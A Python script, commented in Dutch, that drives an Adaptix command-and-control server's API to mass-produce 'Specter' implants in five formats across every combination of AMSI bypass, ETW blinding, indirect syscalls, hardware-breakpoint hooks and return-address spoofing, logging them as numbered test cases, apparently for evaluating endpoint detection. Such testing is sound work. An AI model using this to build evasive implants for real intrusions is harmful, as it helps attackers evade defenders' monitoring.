#!/usr/bin/env python3
"""
Genereert Specter payloads voor alle 160 testcases en schrijft een manifest.
Bestandsnaam = Testcase-ID (T001.exe, T033.exe, T065.dll, T097.bin, T129.exe).
"""

import requests
import base64
import json
import os
import csv
import urllib3

# Onderdruk SSL-waarschuwingen (zelfondertekend certificaat)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= Configuratie =================
ADAPTIX_HOST = "x.x.x.x"
ADAPTIX_PORT = xxx
ENDPOINT = "/endpoint"
BASE_URL = f"https://{ADAPTIX_HOST}:{ADAPTIX_PORT}{ENDPOINT}"

USERNAME = "xxx"
PASSWORD = "xxx"
VERSION = "v2.0"  # Pas aan indien nodig ("v1.2" voor oudere servers)

LISTENER_NAME = "specter1"
AGENT_NAME = "specter"
OUTPUT_DIR = "specter_payloads"
CSV_FILE = "testcase_manifest.csv"

# ================= Evasion opties (spreadsheet-volgorde) =================
# Kolomvolgorde: N=Indirect, O=ETW, P=AMSI, Q=HWBP, R=RetAddr
EVASION_OPTIONS = [
    ("Indirect syscalls",   "syscalls"),   # kolom N
    ("ETW blinding",        "etw_blind"),      # kolom O
    ("AMSI",                "amsi_bypass"),    # kolom P
    ("Hardware BP hooks",   "hwbp_hooks"),     # kolom Q
    ("Return address spoofing", "ret_spoof"),   # kolom R
]

# 32 combinaties in spreadsheet-volgorde (linkerkolom = LSB)
COMBINATIONS = []
for i in range(32):
    combo = tuple((i >> bit) & 1 for bit in range(5))
    COMBINATIONS.append(combo)

# ================= Formaten met ID-bereik en weergavenaam =================
FORMAT_MAP = {
    "exe":    {"value": "Exe",          "ext": ".exe", "start_id": 1,   "label": "Executable"},
    "svc":    {"value": "Service Exe",  "ext": ".exe", "start_id": 33,  "label": "Service Executable"},
    "dll":    {"value": "DLL",          "ext": ".dll", "start_id": 65,  "label": "DLL"},
    "bin":    {"value": "Shellcode",    "ext": ".bin", "start_id": 97,  "label": "Shellcode (bin)"},
    "staged": {"value": "Staged",       "ext": ".exe", "start_id": 129, "label": "Staged loader"},
}

# ================= HTTP-sessie =================
session = requests.Session()
session.verify = False
session.headers.update({"Content-Type": "application/json"})


def login():
    url = f"{BASE_URL}/login"
    payload = {"username": USERNAME, "password": PASSWORD, "version": VERSION}
    resp = session.post(url, json=payload)
    if resp.status_code != 200:
        raise Exception(f"Inloggen mislukt: {resp.status_code} - {resp.text[:200]}")
    token = resp.json().get("access_token")
    if not token:
        raise Exception(f"Geen access_token ontvangen: {resp.json()}")
    session.headers.update({"Authorization": f"Bearer {token}"})
    print("[+] Inloggen succesvol")


def generate_payload(combo, combo_id, fmt_key, fmt_value, start_id):
    evasion_config = {}
    for (_, key), val in zip(EVASION_OPTIONS, combo):
        evasion_config[key] = bool(val)

    agent_config = {"arch": "x64", "format": fmt_value, **evasion_config}

    if fmt_key == "staged":
        agent_config["stage"] = True

    payload = {
        "listener_name": [LISTENER_NAME],
        "agent": AGENT_NAME,
        "config": json.dumps(agent_config),
    }

    resp = session.post(f"{BASE_URL}/agent/generate", json=payload)
    if resp.status_code != 200:
        return False, f"HTTP {resp.status_code}: {resp.text[:200]}"

    data = resp.json()
    if data.get("ok") is False:
        return False, data.get("message", "onbekende fout")

    message = data.get("message", "")
    try:
        _, content_b64 = message.split(":", 1)
        content = base64.b64decode(content_b64)
    except Exception as e:
        return False, f"Decoderen mislukt: {e}"

    testcase_id = start_id + combo_id
    filename = f"T{testcase_id:03d}{FORMAT_MAP[fmt_key]['ext']}"

    os.makedirs(OUTPUT_DIR, exist_ok=True)
    filepath = os.path.join(OUTPUT_DIR, filename)
    with open(filepath, "wb") as f:
        f.write(content)

    return True, filepath


def main():
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    login()

    # Open CSV en schrijf header
    csv_rows = []
    csv_header = [
        "Testcase ID",
        "Payload variant",
        "Indirect syscalls",
        "ETW blinding",
        "AMSI",
        "Hardware BP hooks",
        "Return address spoofing",
    ]

    total = len(FORMAT_MAP) * len(COMBINATIONS)
    ok = fail = idx = 0

    for fmt_key, fmt_info in FORMAT_MAP.items():
        fmt_value = fmt_info["value"]
        start_id = fmt_info["start_id"]
        label = fmt_info["label"]

        for combo_id, combo in enumerate(COMBINATIONS):
            idx += 1
            success, result = generate_payload(
                combo, combo_id, fmt_key, fmt_value, start_id
            )
            testcase_id = f"T{start_id + combo_id:03d}"

            if success:
                ok += 1
                # Bepaal ja/nee per evasion-optie
                ja_nee = ["ja" if val else "nee" for val in combo]
                # Print de regel
                print(
                    f"{testcase_id} | {label:<20} | "
                    f"{ja_nee[0]:<3} | {ja_nee[1]:<3} | {ja_nee[2]:<3} | "
                    f"{ja_nee[3]:<3} | {ja_nee[4]:<3}"
                )
                # Voeg toe aan CSV
                csv_rows.append([testcase_id, label] + ja_nee)
            else:
                fail += 1
                print(f"{testcase_id} | {label:<20} | MISLUKT: {result}")
                # Voeg ook mislukte toe aan CSV, met 'MISLUKT' als waarden
                csv_rows.append([testcase_id, label] + ["MISLUKT"] * 5)

    # Schrijf CSV
    with open(CSV_FILE, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(csv_header)
        writer.writerows(csv_rows)

    print(f"\n{'='*70}")
    print(f"Voltooid: {ok} OK, {fail} MISLUKT")
    print(f"Payloads: {OUTPUT_DIR}/")
    print(f"Manifest: {CSV_FILE}")


if __name__ == "__main__":
    main()
